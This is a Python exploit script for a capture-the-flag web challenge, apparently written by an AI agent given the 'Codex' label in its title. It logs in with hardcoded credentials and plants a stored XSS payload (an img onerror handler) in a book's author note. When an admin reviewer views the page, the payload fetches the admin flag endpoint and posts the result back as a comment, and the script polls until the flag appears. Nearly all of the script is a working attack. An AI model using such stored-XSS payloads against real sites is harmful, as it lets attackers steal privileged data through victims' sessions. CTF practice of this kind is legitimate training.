#!/usr/bin/env python3
import re
import time
from pathlib import Path
from urllib.parse import urljoin

import requests

BASE = "http://chal2.teagod.tech:3000/"
USER = "cx6cd5df0dc54a"
PW = "Pw!4a0bc3cf10cf272f"
BID = "14"
OUT = Path(__file__).with_suffix("").parent / "final_flag_xss_pages"
OUT.mkdir(exist_ok=True)


def save(name, resp):
    (OUT / f"{name}.html").write_text(resp.text, encoding="utf-8", errors="replace")
    print(f"\n=== {name} {resp.status_code} {resp.url} ===")
    flags = re.findall(r"NHNC\{[^}]+\}", resp.text)
    if flags:
        print("FLAGS " + " ".join(flags))
    idx = resp.text.find('<section class="comments"')
    print((resp.text[idx:idx+6000] if idx != -1 else resp.text[:2000]).replace("\n", "\\n"))


def main():
    s = requests.Session()
    s.post(urljoin(BASE, "/login"), data={"username": USER, "password": PW}, timeout=10)
    js = (
        "fetch('/api/admin/flag').then(r=>r.text()).then(t=>{let m=t.match(/NHNC\\{[^}]+\\}/);"
        "fetch('/api/books/14/comments',{method:'POST',headers:{'Content-Type':'application/json'},"
        "body:JSON.stringify({content:m?m[0]:('FLAGRESP:'+t.slice(0,470))})})})"
    )
    payload = f"<img src=x onerror=\"{js}\">"
    data = {
        "title": "Codex final flag xss",
        "summary": "flag callback",
        "author_note": payload,
        "content": "body",
    }
    save("edit", s.post(urljoin(BASE, f"/books/{BID}/edit"), data=data, timeout=10, allow_redirects=True))
    save("submit_review", s.post(urljoin(BASE, f"/books/{BID}/submit-review"), timeout=10, allow_redirects=True))
    for i in range(35):
        r = s.get(urljoin(BASE, f"/books/{BID}"), timeout=10)
        save(f"detail_{i}", r)
        comments = r.text[r.text.find('<section class="comments"'):]
        if "NHNC{" in comments or "FLAGRESP:" in comments:
            return
        time.sleep(3)


if __name__ == "__main__":
    main()
